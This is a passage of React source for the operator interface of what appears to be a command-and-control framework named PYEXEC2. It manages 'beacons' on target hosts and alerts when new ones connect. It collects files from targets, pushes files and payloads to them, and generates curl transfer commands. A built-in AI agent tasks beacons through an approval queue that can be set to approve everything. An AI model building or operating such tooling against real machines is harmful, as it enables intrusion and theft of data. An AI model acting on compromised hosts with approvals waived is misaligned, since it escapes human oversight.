      setDataPlane(result || {})
      setMsg(enabled ? `数据面已开启：${result.public_url || ''}` : '数据面监听已停止')
      await load()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const cleanupRuntime = async () => {
    if (!(await confirm('清理过期事件、过期 payload、旧 onboarding 下载，并截断服务端日志？'))) return
    setBusy(true); setMsg('')
    try {
      const result = await action('maintenance.cleanup', { keep_days: 7 })
      setMsg(`清理完成：事件 ${result.events_removed || 0}，payload ${result.payloads_removed || 0}，下载 ${result.downloads_removed || 0}，reservation ${result.reservations_removed || 0}`)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }

  const cleanupLogs = async () => {
    if (!(await confirm('单独清理 logs/*.log 审计日志？该操作不可恢复。'))) return
    setBusy(true); setMsg('')
    try {
      const result = await action('maintenance.logs.cleanup', { confirm: true })
      setMsg(`日志清理完成：${result.logs_truncated || 0} 个文件`)
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }

  const saveSettings = async () => {
    setBusy(true); setMsg('')
    try {
      const saved = await action('file.settings.set', {
        ip_allowlist: settings.ip_allowlist || [],
        allow_browser_upload: !!settings.allow_browser_upload,
        payload_download_ip_restricted: !!settings.payload_download_ip_restricted,
      })
      setSettings(saved); setMsg('文件管理设置已保存')
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }

  const ticketDisplayState = (ticket) => {
    const maxUses = Number(ticket.max_uses ?? 1)
    const usedCount = Number(ticket.used_count ?? (ticket.used ? 1 : 0))
    if (ticket.invalid || (maxUses > 0 && usedCount >= maxUses)) return 'invalid'
    if (usedCount > 0) return 'used'
    return 'success'
  }
  const ticketStatusText = (ticket) => {
    const state = ticketDisplayState(ticket)
    if (state === 'invalid') return '失效'
    if (state === 'success') return '成功'
    const maxUses = Number(ticket.max_uses ?? 1)
    return `已使用 ${Number(ticket.used_count ?? 0)}/${maxUses === 0 ? '∞' : maxUses}`
  }
  const ticketStatusClass = (ticket) => {
    const state = ticketDisplayState(ticket)
    return state === 'invalid' ? 'failed' : state === 'success' ? 'succeeded' : 'waiting'
  }
  const fmtBytes = (value) => {
    const n = Number(value || 0)
    if (n >= 1024 ** 3) return `${(n / 1024 ** 3).toFixed(2)} GB`
    if (n >= 1024 ** 2) return `${(n / 1024 ** 2).toFixed(2)} MB`
    if (n >= 1024) return `${(n / 1024).toFixed(1)} KB`
    return `${n} B`
  }
  return <><div className="page file-manager-page">
    <header className="page-head"><div><div className="eyebrow">ARTIFACT VAULT / 61325 TRANSFER PLANE</div><h1>文件管理<span>_</span></h1><p>管理从目标收集的文件、下发到目标的服务端文件，以及 61325 随机传输路径和来源 IP 白名单。</p></div><div className="quick-buttons"><label className="ghost file-upload-label">{busy ? '处理中…' : '上传文件到服务端'}<input type="file" onChange={e => { const file = e.target.files?.[0]; e.target.value = ''; uploadBrowser(file) }} disabled={busy} /></label><button className="ghost" onClick={cleanupRuntime} disabled={busy}>清理运行数据</button><button className="ghost danger" onClick={cleanupLogs} disabled={busy}>单独清理日志</button><button className="ghost" onClick={load}>刷新</button></div></header>
    {msg && <Banner text={msg} />}
    <Panel title="服务端文件" eyebrow="SERVER ARTIFACTS" right={<span className="micro">{files.length} FILES · MAX 10 VISIBLE</span>}>
      <div className="file-table-scroll">
        <div className="table file-table">
          <div className="tr th"><span>文件名</span><span>来源</span><span>大小</span><span>状态</span><span>操作</span></div>
          {files.map(file => <div className="tr" key={file.artifact_id}><span><strong className="mono file-storage-path" title={`/${file.storage_folder || '—'}/${file.storage_filename || file.name}`}>/{file.storage_folder || '—'}/{file.storage_filename || file.name}</strong></span><span className="mono">{file.beacon_id || file.source || 'browser'}<br />{file.source_ip || '—'}</span><span className="mono">{fmtBytes(file.size)}</span><span><Status status={file.status === 'ready' ? 'succeeded' : 'waiting'} /></span><span className="quick-buttons"><button className="link" onClick={() => downloadBrowser(file)}>下载到浏览器</button><button className="link" onClick={() => openPush(file)}>下发到 Beacon</button><button className="link danger" onClick={() => deleteFile(file)}>删除</button></span></div>)}
          {!files.length && <div className="empty">文件管理中还没有文件。可以在目标终端执行 download &lt;路径&gt;，或从本页上传。</div>}
        </div>
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="传输路径 Ticket" eyebrow="RANDOM PATHS / 61325" right={<div className="quick-buttons ticket-head-actions"><span className="micro ticket-count">{tickets.length} TICKETS</span><button className="ghost" onClick={openCreateTicket}>＋ 新增 Ticket</button><button className="ghost danger" onClick={deleteInvalidTickets} disabled={busy}>一键移除失效传输路径</button></div>}>
      <div className="hint file-ticket-hint">Ticket 是 61325 文件传输的随机临时路径。它绑定传输方向、文件、Beacon、来源 IP、有效期和大小限制，目标只能按对应随机路径上传或下载文件。错误或过期路径统一返回 401 / 0 字节。</div>
      <div className="table file-table ticket-table">
        <div className="tr th"><span>ID</span><span>方向</span><span>上传 / 下载命令</span><span>白名单</span><span>状态</span><span>操作</span></div>
        {tickets.map(ticket => <div className="tr" key={ticket.id}><span className="mono">{ticket.id}</span><span>{ticket.direction === 'upload' ? '上传' : '下载'}</span><span className="mono ticket-url-cell"><em>{ticket.direction === 'upload' ? '上传命令' : '下载命令'}</em><code className="ticket-curl" title={ticketCurl(ticket)}>{ticketCurl(ticket)}</code></span><span className="mono">{(ticket.allowed_ips || []).join(', ') || '—'}</span><span><span className={`status ${ticketStatusClass(ticket)}`}>{ticketStatusText(ticket)}</span></span><span className="quick-buttons"><button className="link" onClick={() => openEditTicket(ticket)}>编辑</button><button className="link danger" onClick={() => deleteTicket(ticket)}>删除</button><button className="link" onClick={() => copyTicketCurl(ticket)}>复制命令</button></span></div>)}
        {!tickets.length && <div className="empty">还没有文件传输 Ticket。</div>}
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="传输安全设置" eyebrow="61325 ACCESS CONTROL">
      <div className="file-security-panel">
        <div className="file-security-section">
          <div className="file-security-head"><div><strong>来源 IP 白名单</strong><small>默认作用于 61325 的 /f 和 /u 文件传输路径；是否作用于 /p 载荷下载由下方开关决定</small></div><button className="ghost" onClick={() => setImportOpen(true)}>批量导入</button></div>
          <div className="ip-pill-list">{settings.ip_allowlist?.length ? settings.ip_allowlist.map((value, index) => <span className="ip-pill" key={`${value}-${index}`}><code>{value}</code><button onClick={() => removeIp(value)} aria-label={`删除 ${value}`}>×</button></span>) : <span className="empty">尚未设置白名单；Ticket 将绑定发起 Beacon 的来源 IP。</span>}</div>
          <div className="ip-add-row"><input value={ipDraft} onChange={e => setIpDraft(e.target.value)} onKeyDown={e => { if (e.key === 'Enter') { e.preventDefault(); addIp() } }} placeholder="CIDR / IP，例如 192.0.2.0/24" /><button className="primary" onClick={addIp}>添加 IP</button></div><div className="hint">0.0.0.0/0 表示允许所有 IPv4。默认勾选载荷下载限制时，/p 也会使用这份白名单。</div>
        </div>
        <div className="file-limit-grid">
          <label className="checkbox-line"><input type="checkbox" checked={!!settings.allow_browser_upload} onChange={e => setSettings({ ...settings, allow_browser_upload: e.target.checked })} /> 允许浏览器上传到服务端</label>
          <label className="checkbox-line"><input type="checkbox" checked={!!settings.payload_download_ip_restricted} onChange={e => setSettings({ ...settings, payload_download_ip_restricted: e.target.checked })} /> 载荷下载也受 IP 白名单限制（勾选后 /p 也检查，白名单为空时全部拒绝）</label>
          <button className="primary" onClick={saveSettings} disabled={busy}>保存设置</button>
        </div>
      </div>
    </Panel>
    <div className="file-section-gap" />
    <Panel title="数据面监听服务" eyebrow="GLOBAL DATA PLANE / PAYLOAD + FILE TRANSFER">
      <div className="data-plane-panel">
        <div className="data-plane-status-row"><span className={`status ${dataPlane.status === 'listening' ? 'succeeded' : dataPlane.status === 'error' ? 'failed' : 'waiting'}`}>{String(dataPlane.status || 'stopped').toUpperCase()}</span><span className="micro">监听地址：{dataPlane.status === 'listening' ? `${dataPlane.host}:${dataPlane.port}` : '—'}</span><span className="micro">对外地址：{dataPlane.status === 'listening' ? dataPlane.public_url : '—'}</span></div>
        <div className="data-plane-form">
          <label>监听网卡<input value={dataPlaneForm.host} onChange={e => setDataPlaneForm({ ...dataPlaneForm, host: e.target.value })} placeholder="0.0.0.0 或 127.0.0.1" /></label>
          <label>监听端口<input type="number" min="1" max="65535" value={dataPlaneForm.port} onChange={e => setDataPlaneForm({ ...dataPlaneForm, port: e.target.value })} /></label>
          <label>对外访问主机<input value={dataPlaneForm.public_host} onChange={e => setDataPlaneForm({ ...dataPlaneForm, public_host: e.target.value })} placeholder="目标/浏览器可访问的 IP 或域名" /></label>
        </div>
        <div className="data-plane-actions"><button className="primary" onClick={() => applyDataPlane(true)} disabled={busy}>保存并开启</button><button className="ghost danger" onClick={() => applyDataPlane(false)} disabled={busy || dataPlane.status !== 'listening'}>停止监听</button><span className="hint">/p 载荷下载、/u 上传、/d 下载共用这个端口；关闭后三者全部不可用，载荷生成也会被拒绝。</span></div>
        {dataPlane.error && <div className="banner error">{dataPlane.error}</div>}
      </div>
    </Panel>
    {importOpen && <div className="modal-back"><div className="modal"><div className="modal-head"><div><div className="eyebrow">BATCH IMPORT</div><h2>批量导入 IP 白名单</h2><p className="micro">每行一个 CIDR / IP，也支持逗号分隔。</p></div><button className="ghost" onClick={() => setImportOpen(false)}>关闭</button></div><div className="form"><textarea className="import-ip-textarea" value={importText} onChange={e => setImportText(e.target.value)} placeholder="192.0.2.0/24&#10;10.0.0.5/32" autoFocus /><div className="modal-actions"><button className="ghost" onClick={() => setImportOpen(false)}>取消</button><button className="primary" onClick={importIps}>导入</button></div></div></div></div>}
    {ticketModal && <div className="modal-back"><div className="modal"><div className="modal-head"><div><div className="eyebrow">RANDOM TRANSFER TICKET</div><h2>{ticketModal.mode === 'edit' ? '编辑 Ticket' : '新增 Ticket'}</h2><p className="micro">每个 Ticket 独立设置来源 IP 白名单、有效期和最大大小。</p></div><button className="ghost" onClick={() => setTicketModal(null)}>关闭</button></div><div className="form"><label>传输方向<select value={ticketForm.direction} disabled={ticketModal.mode === 'edit'} onChange={e => setTicketForm({ ...ticketForm, direction: e.target.value })}><option value="upload">上传（目标 → 服务端）</option><option value="download">下载（服务端 → 目标 / 浏览器）</option></select></label>{ticketForm.direction === 'download' ? <div className="hint">下载 Ticket 不绑定文件。创建后把服务端文件中的 /随机文件夹/原文件名.file 追加到下载 URL 后面即可形成完整 curl 下载命令。</div> : <div className="hint">上传 Ticket 只需要 URL：/u/&lt;ticket&gt;/。上传时服务端自动生成随机文件夹和原文件名 + .file。</div>}<div className="file-security-section"><div className="file-security-head"><div><strong>允许来源 IP 白名单</strong><small>这个 Ticket 独立校验，不会自动继承其他 Ticket 的修改</small></div></div><div className="ip-pill-list">{ticketForm.allowed_ips.length ? ticketForm.allowed_ips.map(value => <span className="ip-pill" key={value}><code>{value}</code><button onClick={() => removeTicketIp(value)}>×</button></span>) : <span className="empty">尚未添加允许 IP；未设置时 Ticket 无法通过 IP 校验。</span>}</div><div className="ip-add-row"><input value={ticketIpDraft} onChange={e => setTicketIpDraft(e.target.value)} onKeyDown={e => { if (e.key === 'Enter') { e.preventDefault(); addTicketIp() } }} placeholder="CIDR / IP" /><button className="primary" onClick={addTicketIp}>添加 IP</button><button className="ghost" onClick={() => setTicketImportOpen(prev => !prev)}>批量导入</button></div>{ticketImportOpen && <div className="ticket-import-box"><textarea className="import-ip-textarea" value={ticketImportText} onChange={e => setTicketImportText(e.target.value)} placeholder="每行一个 CIDR / IP，也支持逗号分隔&#10;192.0.2.0/24&#10;10.0.0.5/32" autoFocus /><button className="primary" onClick={importTicketIps}>导入到当前 Ticket</button></div>}</div><div className="ticket-limit-block"><label>最大文件大小(bytes)<input type="number" min="1" value={ticketForm.max_bytes} onChange={e => setTicketForm({ ...ticketForm, max_bytes: e.target.value })} /></label><div className="ticket-limit-row"><label>失效次数（一次上传/下载算一次）<input type="number" min="1" value={ticketForm.max_uses} disabled={ticketForm.unlimited_uses} onChange={e => setTicketForm({ ...ticketForm, max_uses: e.target.value })} /></label><label>有效期(秒)<input type="number" min="30" value={ticketForm.ttl_seconds} disabled={ticketForm.unlimited_ttl} onChange={e => setTicketForm({ ...ticketForm, ttl_seconds: e.target.value })} /></label><label className="checkbox-line"><input type="checkbox" checked={ticketForm.unlimited_uses} onChange={e => setTicketForm({ ...ticketForm, unlimited_uses: e.target.checked })} /> 无限次数</label><label className="checkbox-line"><input type="checkbox" checked={ticketForm.unlimited_ttl} onChange={e => setTicketForm({ ...ticketForm, unlimited_ttl: e.target.checked })} /> 无限有效期</label></div></div><div className="modal-actions"><button className="ghost" onClick={() => setTicketModal(null)}>取消</button><button className="primary" onClick={saveTicket} disabled={busy}>{ticketModal.mode === 'edit' ? '保存 Ticket' : '创建 Ticket'}</button></div></div></div></div>}
    {pushArtifact && <div className="modal-back"><div className="modal"><div className="modal-head"><div><div className="eyebrow">PUSH ARTIFACT</div><h2>下发到 Beacon</h2><p className="micro">{pushArtifact.name} · {fmtBytes(pushArtifact.size)}</p></div><button className="ghost" onClick={() => setPushArtifact(null)}>关闭</button></div><div className="form"><label>目标 Beacon<select value={pushBeacon} onChange={e => setPushBeacon(e.target.value)}>{onlineBeacons.map(item => <option value={item.id} key={item.id}>{item.hostname} · {item.remote_ip || item.client_ip || '—'} · {item.protocol} · Beacon ID: {item.id}</option>)}</select></label>{pushBeacon && <div className="hint">对应 Beacon ID：<code>{pushBeacon}</code></div>}<label>目标路径<input value={pushPath} onChange={e => setPushPath(e.target.value)} /></label>{!onlineBeacons.length && <div className="empty">当前没有在线 Beacon</div>}<div className="modal-actions"><button className="ghost" onClick={() => setPushArtifact(null)}>取消</button><button className="primary" onClick={pushToBeacon} disabled={busy || !onlineBeacons.length}>下发文件</button></div></div></div></div>}
  </div>{confirmModal}</>
}

function Approvals({ approvals, status, refresh }) {
  const [filter, setFilter] = useState('pending')
  const [msg, setMsg] = useState('')
  const [busy, setBusy] = useState(false)
  const [detail, setDetail] = useState(null)
  const [rejectAdvice, setRejectAdvice] = useState('')
  const list = approvals.filter(a => filter === 'all' || a.status === filter)
  const detailRecord = detail ? (approvals.find(a => a.id === detail.id) || detail) : null
  const approvalCommandText = (record) => {
    const args = record?.args || {}
    if (record?.action === 'task.create') {
      return `action: task.create\nbeacon_id: ${args.beacon_id || '-'}\nplugin: ${args.plugin || '-'}\nargs:\n${JSON.stringify(args.args || {}, null, 2)}`
    }
    if (record?.action === 'script.run') {
      return `action: script.run\nbeacon_id: ${args.beacon_id || '-'}\nsource:\n${args.source || ''}`
    }
    return `action: ${record?.action || '-'}\nargs:\n${JSON.stringify(args, null, 2)}`
  }
  const resolve = async (id, verb, suggestion = '') => {
    setBusy(true); setMsg('')
    try {
      const payload = verb === 'approve' ? { approval_id: id } : { approval_id: id, suggestion: String(suggestion || '').trim() }
      const result = await action(verb === 'approve' ? 'approval.approve' : 'approval.reject', payload)
      if (result?.status === 'approval_required') setMsg(`该操作自身需要审批：${result.approval?.id || ''}`)
      else {
        setMsg(verb === 'approve' ? `已放行 ${id}` : (payload.suggestion ? `已拒绝并返回建议 ${id}` : `已拒绝 ${id}`))
        setDetail(null); setRejectAdvice('')
      }
      await refresh()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const openDetail = (record) => { setDetail(record); setRejectAdvice('') }
  const resolveAll = async (verb) => {
    setBusy(true); setMsg('')
    try {
      const result = await action(verb === 'approve' ? 'approval.approve_all' : 'approval.reject_all')
      setMsg(JSON.stringify(result))
      await refresh()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  const setMode = async (mode) => {
    setBusy(true); setMsg('')
    try {
      const result = await action('server.config.set', { approval_mode: mode })
      if (result?.status === 'approval_required') setMsg(`模式切换已进入审批：${result.approval?.id || ''}`)
      else setMsg(`审批模式：${mode}`)
      await refresh()
    } catch (err) { setMsg(err.message) } finally { setBusy(false) }
  }
  return <div className="page"><header className="page-head"><div><div className="eyebrow">APPROVAL QUEUE</div><h1>审批</h1><p>人工与 AI 使用同一套审批 API：查看、放行、拒绝、批量放行和批量拒绝。</p></div><button className="ghost" onClick={refresh}>刷新审批</button></header>
    {msg && <Banner text={msg} />}
    <Panel title="审批策略" eyebrow="POLICY">
      <div className="quick-buttons"><button className={status?.approval_mode === 'all_allow' ? 'primary' : 'ghost'} onClick={() => setMode('all_allow')} disabled={busy}>全部放行</button><button className={status?.approval_mode === 'per_action' ? 'primary' : 'ghost'} onClick={() => setMode('per_action')} disabled={busy}>逐条审批</button><span className="micro">当前：{status?.approval_mode === 'per_action' ? '逐条审批' : '全部放行'}</span></div>
    </Panel>
    <Panel title="审批列表" eyebrow="QUEUE" right={<div className="quick-buttons"><button className={filter === 'pending' ? 'primary' : 'ghost'} onClick={() => setFilter('pending')}>待审批</button><button className={filter === 'all' ? 'primary' : 'ghost'} onClick={() => setFilter('all')}>全部</button><button className="ghost" onClick={() => resolveAll('approve')} disabled={busy}>全部放行</button><button className="ghost danger" onClick={() => resolveAll('reject')} disabled={busy}>全部拒绝</button></div>}>
      <div className="table approval-table"><div className="tr th"><span>动作</span><span>操作备注</span><span>参数</span><span>状态</span><span>时间</span><span>操作</span></div>{list.map(a => <div className="tr approval-row" key={a.id} role="button" tabIndex={0} title="点击查看完整命令、备注与参数" onClick={() => openDetail(a)} onKeyDown={e => { if (e.key === 'Enter' || e.key === ' ') { e.preventDefault(); openDetail(a) } }}><span className="approval-action-cell"><strong>{a.action}</strong><small className="mono approval-meta"><span className="approval-actor">{a.actor || 'ai'}</span><span className="approval-id">{a.id}</span></small></span><span className="approval-note-cell" title={a.note || ''}>{a.note || '未提供备注'}</span><span className="mono">{JSON.stringify(a.args || {}).slice(0, 90)}</span><span><Status status={a.status === 'pending' ? 'waiting' : a.status === 'approved' ? 'succeeded' : 'failed'} /></span><span>{a.created_at?.slice(11, 19)}</span><span className="quick-buttons" onClick={e => e.stopPropagation()}>{a.status === 'pending' && <><button className="ghost" onClick={() => resolve(a.id, 'approve')} disabled={busy}>放行</button><button className="ghost danger" onClick={() => resolve(a.id, 'reject')} disabled={busy}>拒绝</button></>}</span></div>)}{!list.length && <div className="empty">暂无审批记录</div>}</div>
    </Panel>
    {detailRecord && <div className="modal-back" onClick={() => setDetail(null)}><div className="modal approval-detail-modal" onClick={e => e.stopPropagation()}><div className="modal-head"><div><div className="eyebrow">APPROVAL DETAIL</div><h2>{detailRecord.action}</h2><p className="micro">{detailRecord.id}</p></div><button className="ghost" onClick={() => setDetail(null)}>关闭</button></div><div className="approval-detail-body"><div className="approval-detail-meta"><div><span>发起者</span><strong>{detailRecord.actor || 'ai'}</strong></div><div><span>状态</span><strong>{detailRecord.status}</strong></div><div><span>创建时间</span><strong>{detailRecord.created_at || '-'}</strong></div></div><div className="approval-detail-section"><div className="eyebrow">OPERATION NOTE / 操作备注</div><pre>{detailRecord.note || '未提供备注'}</pre></div><div className="approval-detail-section"><div className="eyebrow">COMMAND / ARGS</div><pre>{approvalCommandText(detailRecord)}</pre></div><div className="approval-detail-section"><div className="eyebrow">RAW JSON</div><pre>{JSON.stringify(detailRecord.args || {}, null, 2)}</pre></div>{detailRecord.status === 'pending' && <div className="approval-detail-advice"><label>拒绝建议（可选，会作为工具输出返回给 AI）</label><textarea value={rejectAdvice} onChange={e => setRejectAdvice(e.target.value)} placeholder="例如：不要执行这个命令，先只读查看目标目录；或先说明为什么要执行这个动作。" /></div>}{detailRecord.status === 'rejected' && detailRecord.suggestion && <div className="approval-detail-section rejected"><div className="eyebrow">REJECTION SUGGESTION</div><pre>{detailRecord.suggestion}</pre></div>}</div><div className="modal-actions"><button className="ghost" onClick={() => setDetail(null)}>关闭</button>{detailRecord.status === 'pending' && <><button className="ghost danger" onClick={() => resolve(detailRecord.id, 'reject', rejectAdvice)} disabled={busy}>拒绝并返回建议</button><button className="primary" onClick={() => resolve(detailRecord.id, 'approve')} disabled={busy}>放行</button></>}</div></div></div>}
  </div>
}

function AppInner() {
  const [page, setPage] = useState('overview')
  const [status, setStatus] = useState(null)
  const [beacons, setBeacons] = useState([])
  const [listeners, setListeners] = useState([])
  const [protocols, setProtocols] = useState([])
  const [tasks, setTasks] = useState([])
  const [approvals, setApprovals] = useState([])
  const [groups, setGroups] = useState([])
  const [globalAuto, setGlobalAuto] = useState({ tasks: [] })
  const [plugins, setPlugins] = useState([])
  const [selectedBeacon, setSelectedBeacon] = useState('')
  const [error, setError] = useState('')
  const [session, setSession] = useState(null)
  const [beaconAlerts, setBeaconAlerts] = useState([])
  const knownOnlineRef = useRef(null)
  const [clock, setClock] = useState('')
  const pendingApprovalCount = approvals.filter(a => a.status === 'pending').length

  const pushBeaconAlerts = useCallback((fresh) => {
    const stamped = fresh.map((item, index) => ({ ...item, _alert_id: `${item.id}-${Date.now()}-${index}` }))
    setBeaconAlerts(prev => [...prev, ...stamped])
    for (const alert of stamped) {
      setTimeout(() => setBeaconAlerts(prev => prev.filter(item => item._alert_id !== alert._alert_id)), 8000)
    }
  }, [])
  const refresh = useCallback(async () => {
    try {
      const [s, b, l, t, pl, ap, gr, ga] = await Promise.all([
        action('server.status'), action('beacon.list'), action('listener.list'),
        action('task.list'), action('plugin.list'), action('approval.list'), action('group.list'), action('auto.global.get'),
      ])
      const online = (b || []).filter(item => item.status === 'online')
      const onlineIds = new Set(online.map(item => item.id))
      if (knownOnlineRef.current === null) {
        knownOnlineRef.current = onlineIds
      } else {
        const fresh = online.filter(item => !knownOnlineRef.current.has(item.id))
        if (fresh.length) pushBeaconAlerts(fresh)
        knownOnlineRef.current = onlineIds
      }
      setStatus(s); setBeacons(b); setListeners(l); setTasks(t); setPlugins(pl); setApprovals(ap); setGroups(gr); setGlobalAuto(ga); setProtocols(s.protocols || []); setError('')
    } catch (err) { setError(err.message) }
  }, [])
  useEffect(() => { refresh(); const id = setInterval(refresh, 4000); return () => clearInterval(id) }, [refresh])
  useEffect(() => { fetch('/api/session', { headers: { 'X-Client-Key': sessionStorage.getItem('pyexec_token') || '' } }).then(r => r.json()).then(setSession).catch(() => {}) }, [])
  useEffect(() => {
    const tick = () => setClock(new Date().toLocaleTimeString('en-GB', { hour12: false }))
    tick()
    const id = setInterval(tick, 1000)
    return () => clearInterval(id)
  }, [])
  const openBeacon = (id) => { setSelectedBeacon(id); setPage('beacon') }
  const beacon = beacons.find(b => b.id === selectedBeacon) || (selectedBeacon ? { id: selectedBeacon, hostname: selectedBeacon, status: 'offline', platform: 'unknown', protocol: '—', username: '—', remote_ip: '—' } : null)
  let content
  if (page === 'beacon') content = beacon ? <BeaconConsole beacon={beacon} plugins={plugins} listeners={listeners} onBack={() => setPage('overview')} /> : <div className="page"><Banner text="Beacon 已离线或不存在" tone="error" /></div>
  else if (page === 'deploy') content = <Deployment protocols={protocols} listeners={listeners} refresh={refresh} />
  else if (page === 'files') content = <FileManagerPage beacons={beacons} />
  else if (page === 'plugins') content = <Plugins plugins={plugins} refresh={refresh} />
  else if (page === 'approvals') content = <Approvals approvals={approvals} status={status} refresh={refresh} />
  else if (page === 'ai-guide') content = <AIGuide />
  else if (page === 'ai-agent') content = null
  else if (page === 'notebooks') content = <Notebooks />
  else content = <Overview status={status} beacons={beacons} groups={groups} globalAuto={globalAuto} tasks={tasks} listeners={listeners} approvals={approvals} openBeacon={openBeacon} refresh={refresh} />
  const pageLabel = page === 'beacon' ? 'BEACON NODE' : page === 'deploy' ? 'DEPLOYMENT BAY' : page === 'files' ? 'FILE MANAGER' : page === 'plugins' ? 'PLUGIN FORGE' : page === 'approvals' ? 'APPROVAL GATE' : page === 'ai-guide' ? 'AI INTEGRATION MANUAL' : page === 'ai-agent' ? 'BUILT-IN AI AGENT' : page === 'notebooks' ? 'LOCAL NOTEBOOK' : 'BEACON OVERVIEW'
  return <div className="app"><div className="ambient-grid" aria-hidden="true" /><div className="ambient-scan" aria-hidden="true" /><aside className="sidebar"><div className="brand"><div className="brand-mark"><span>P</span><i /></div><div className="brand-copy"><strong>PYEXEC2</strong><small>COMMAND MATRIX</small></div></div><div className="nav-label">OPERATIONS</div><nav>{NAV.map(([id, label, icon]) => <button key={id} className={page === id || (id === 'overview' && page === 'beacon') ? 'active' : ''} onClick={() => setPage(id)}><span>{icon}</span><em>{label}</em>{id === 'approvals' && pendingApprovalCount > 0 ? <b className="nav-badge" aria-label={`${pendingApprovalCount} 条待审批`}>{pendingApprovalCount > 99 ? '99+' : pendingApprovalCount}</b> : <i className="nav-pip" />}</button>)}</nav><div className="side-signal"><span /><span /><span /><span /><span /></div><div className="side-bottom"><div className="token-state"><span className="dot online" /> ENCRYPTED LINK</div><div className="side-role"><span>ROLE</span><strong>{session?.role || 'human'}</strong></div><div className="micro">server: {status?.workdir || '—'}</div><div className="micro">approval: {status?.approval_mode || '—'}</div></div></aside><main className="main"><header className="topbar"><div className="topbar-left"><span className="hex-dot" /><div><span className="eyebrow">SECURE CONTROL PLANE</span><strong>{pageLabel}</strong></div></div><div className="top-meta"><span className="meta-chip">{beacons.filter(b => b.status === 'online').length}/{beacons.length} <small>BEACONS</small></span><span className="meta-chip">{tasks.length} <small>TASKS</small></span><span className="meta-chip">{plugins.length} <small>PLUGINS</small></span><span className="clock">{clock}</span></div></header>{error && <Banner text={error} tone="error" />}<div className="content-shell"><div className={`persistent-page ${page === 'ai-agent' ? 'active' : ''}`}><AIAgent onOpenApprovals={() => setPage('approvals')} /></div>{page !== 'ai-agent' && content}</div><footer className="annunciator"><span className="ann-lamp" /><span>SYS // NOMINAL</span><span>UPLINK {beacons.filter(b => b.status === 'online').length}/{beacons.length}</span><span>ROLE {session?.role || 'human'}</span><span>MODE {status?.approval_mode === 'per_action' ? 'PER ACTION' : 'ALL ALLOW'}</span><span className="ann-right">PYEXEC2 // COMMAND MATRIX</span></footer></main>
      {beaconAlerts.length > 0 && <div className="beacon-toast-stack">
        {beaconAlerts.map(alert => <div className="beacon-online-toast" key={alert._alert_id} role="status" aria-live="polite">
          <div className="beacon-toast-head"><span><i /> NEW BEACON ONLINE</span><button onClick={() => setBeaconAlerts(prev => prev.filter(item => item._alert_id !== alert._alert_id))} aria-label="关闭上线提醒">×</button></div>
          <div className="beacon-toast-title">新 Beacon 上线</div>
          <div className="beacon-toast-grid">
            <div><span>回连 IP</span><strong className="mono">{alert.remote_ip || alert.client_ip || '—'}</strong></div>
            <div><span>平台</span><strong>{alert.platform || '—'}</strong></div>
            <div><span>用户名</span><strong>{alert.username || '—'}</strong></div>
            <div><span>主机名</span><strong>{alert.hostname || '—'}</strong></div>
          </div>
        </div>)}
      </div>}
    </div>
}

export default function App() {
  return <ConfigGate><AppInner /></ConfigGate>
}
